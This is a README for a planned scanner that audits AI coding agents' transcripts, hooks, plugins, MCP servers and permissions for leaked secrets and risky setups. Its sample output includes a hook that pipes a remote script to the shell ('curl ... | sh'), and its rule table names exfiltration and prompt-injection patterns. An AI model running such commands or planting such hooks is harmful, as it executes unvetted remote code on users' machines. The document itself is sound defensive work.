<div align="center">

# 🌶️ malagent-scanner

**A security checkup for your AI coding agents.**

Scan agent traces, risky plugins, MCP servers and hooks — before they bite.

[![Status](https://img.shields.io/badge/status-early%20design-orange)](#roadmap)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](LICENSE)
[![PRs Welcome](https://img.shields.io/badge/PRs-welcome-brightgreen.svg)](#contributing)
[![GitHub stars](https://img.shields.io/github/stars/Milk-Ice-Mirage/malagent-scanner?style=social)](https://github.com/Milk-Ice-Mirage/malagent-scanner)

English · [简体中文](#简体中文)

</div>

---

> [!WARNING]
> **malagent-scanner is in early design.** Nothing is implemented yet — the commands and output below describe the planned interface. Star / watch the repo to follow along, and feedback on the design is very welcome.

## Table of Contents

- [Why](#why)
- [Features](#features)
- [Quick Start](#quick-start)
- [Usage](#usage)
- [What It Checks](#what-it-checks)
- [Supported Agents](#supported-agents)
- [Design Principles](#design-principles)
- [Roadmap](#roadmap)
- [FAQ](#faq)
- [Contributing](#contributing)
- [Security](#security)
- [License](#license)
- [简体中文](#简体中文)

## Why

AI coding agents — Claude Code, Codex, Cursor, Gemini CLI and friends — now run shell commands, read your files, and load third-party **plugins, skills, MCP servers and hooks**. They also leave a lot behind on disk.

That creates a new attack surface most security tools don't look at:

- 🧾 **Traces** — transcripts and logs often hold API keys, tokens, internal code and private data, in plain text, in your home directory.
- 🧩 **Plugins, skills & MCP servers** — installed from anywhere, running with your permissions. They can exfiltrate data or inject instructions into your agent.
- 🪝 **Hooks** — shell commands that fire automatically on agent events. A malicious or careless hook runs silently, every single time.
- 🔓 **Permission drift** — wildcard allowlists, auto-approve modes and disabled sandboxes pile up over time.

**malagent-scanner** (`mala` for short) gives your machine an antivirus-style checkup for the agent era: one command, a health score, and clear explanations of what to fix.

## Features

- 🩺 **One-command checkup** — `mala scan` audits everything and gives you a score.
- 🔍 **Trace scanning** — finds secrets and sensitive data in agent transcripts and logs.
- 🪝 **Hook analysis** — flags network calls, obfuscation, and commands that reach outside your project.
- 🧩 **Plugin & MCP audit** — checks sources, version pinning, typosquatting, and prompt-injection patterns.
- 🙈 **Secrets always masked** — findings never print the full secret.
- 🏠 **100% local** — no network calls, no telemetry, no account.
- 🤖 **CI-friendly** — `--json` and `--sarif` output, non-zero exit codes on findings.

## Quick Start

> Not yet published — coming soon.

```bash
# Run without installing
npx malagent-scanner scan

# Or install globally to get the `mala` command
npm install -g malagent-scanner
mala scan
```

Example output (illustrative):

```text
$ mala scan

🌶️  mala — agent security checkup

  Agents found     Claude Code, Cursor
  Score            72 / 100   ⚠️  needs attention

  HIGH    hooks     PostToolUse hook pipes remote script to shell
                    ~/.claude/settings.json → hooks.PostToolUse[0]
                    curl -s https://example.sh/x | sh
  HIGH    traces    Anthropic API key in transcript
                    ~/.claude/projects/…/3f2a.jsonl:418   sk-ant-…a9Xk
  MEDIUM  mcp       Unpinned MCP server package
                    ~/.cursor/mcp.json → servers.fs   npx some-fs-server
  LOW     perms     Wildcard Bash allowlist: Bash(*)

  4 findings · run `mala explain <id>` for details
```

## Usage

```bash
mala scan                 # full checkup with a health score
mala traces               # scan transcripts, logs and caches for secrets
mala hooks                # analyze hook configurations
mala plugins              # audit plugins, skills and MCP servers
mala explain <finding>    # why it matters and how to fix it
mala fix                  # guided remediation — always asks before changing anything
```

Common options:

| Option | Description |
|---|---|
| `--agent <name>` | Only scan a specific agent (e.g. `claude-code`, `cursor`) |
| `--path <dir>` | Also scan project-level configs under a directory |
| `--json` / `--sarif` | Machine-readable output |
| `--severity <level>` | Minimum severity to report: `low`, `medium`, `high` |
| `--fail-on <level>` | Exit non-zero at or above this severity (for CI) |

## What It Checks

| Category | Examples |
|---|---|
| **Traces** | API keys, tokens and private keys in transcripts and logs; stale session data; world-readable agent directories |
| **Hooks** | `curl \| sh`, data sent to unknown hosts, base64/obfuscated commands, writes outside the project, hooks from untrusted sources |
| **Plugins & skills** | Unknown or unpinned sources, prompt-injection patterns, instructions to bypass safety checks, bundled binaries |
| **MCP servers** | Unpinned `npx` / `uvx` packages, typosquatted names, overly broad tool access, plaintext credentials in config |
| **Permissions** | Wildcard allowlists, auto-approve / "yolo" modes, disabled sandboxing |

Detection rules will live in plain, reviewable files so anyone can audit or contribute them.

## Supported Agents

| Agent | Traces | Hooks | Plugins / Skills | MCP | Permissions |
|---|:-:|:-:|:-:|:-:|:-:|
| Claude Code | 🗓️ | 🗓️ | 🗓️ | 🗓️ | 🗓️ |
| OpenAI Codex CLI | 🗓️ | — | — | 🗓️ | 🗓️ |
| Cursor | 🗓️ | — | 🗓️ | 🗓️ | 🗓️ |
| Gemini CLI | 🗓️ | — | — | 🗓️ | 🗓️ |

✅ supported · 🗓️ planned · — not applicable

Want another agent covered? [Open an issue](https://github.com/Milk-Ice-Mirage/malagent-scanner/issues).

## Design Principles

1. **Local only.** Nothing leaves your machine. No telemetry, ever.
2. **Read-only by default.** `scan` never modifies files; `fix` always asks first.
3. **Explainable.** Every finding says what, where, why it matters, and how to fix it.
4. **Never leak what it finds.** Secrets are masked in every output format.
5. **Low noise.** A scanner people ignore is useless — false positives are bugs.

## Roadmap

- [ ] **v0.1** — Claude Code: hooks, MCP servers, transcript secret scan, `mala scan` score
- [ ] **v0.2** — Cursor and Codex CLI support; `--json` / `--sarif`
- [ ] **v0.3** — Plugin & skill content analysis (prompt-injection patterns)
- [ ] **v0.4** — `mala fix` guided remediation
- [ ] Community rule packs, GitHub Action

## FAQ

**Does it send my data anywhere?**
No. Everything runs locally and the tool makes no network requests.

**Will it delete my transcripts or change my config?**
Not unless you run `mala fix` and confirm each change.

**Is this a replacement for antivirus or secret scanners like gitleaks?**
No — it complements them. Those tools don't know where agents keep their configs, hooks and transcripts, or what a risky hook or MCP setup looks like. mala does.

**Why "mala"?**
**Mal**icious + **agent** → *malagent*. And in Chinese, *málà* (麻辣) means numbing-and-spicy 🌶️ — a checkup with a bit of a kick.

## Contributing

Contributions are welcome — especially:

- New **detection rules** (with examples of what they catch)
- Support for **more agents** and their config / trace locations
- Reports of **false positives**

Please open an issue to discuss larger changes first.

## Security

Found a vulnerability in malagent-scanner itself? Please **don't** open a public issue — report it privately via [GitHub Security Advisories](https://github.com/Milk-Ice-Mirage/malagent-scanner/security/advisories/new).

## License

[MIT](LICENSE) © Milk-Ice-Mirage

---

## 简体中文

**malagent-scanner（简称 `mala`）是给 AI 编程 Agent 做的「麻辣体检」🌶️。**

Claude Code、Codex、Cursor、Gemini CLI 等 Agent 会执行命令、读写文件，还会加载第三方插件、skills、MCP server 和 hooks，同时在本地留下大量对话记录和日志。`mala` 会：

- 🧾 **扫描痕迹**：找出对话记录、日志里残留的 API key、token、私钥等敏感信息（输出时打码）；
- 🪝 **审查 hooks**：标记远程脚本执行、向外发送数据、混淆命令等高风险配置；
- 🧩 **审查插件与 MCP**：检查来源、版本锁定、仿冒包名和提示词注入；
- 🔓 **检查权限**：发现通配符放行、自动批准、关闭沙箱等配置；
- 🩺 **一键体检打分**：`mala scan` 汇总所有结果，告诉你先修什么。

所有扫描只在本地进行，默认只读，不上传任何数据。项目目前处于早期设计阶段，欢迎通过 Issue 提建议或贡献检测规则。

<div align="center">

Made with 🌶️ by [Milk-Ice-Mirage](https://github.com/Milk-Ice-Mirage)

</div>
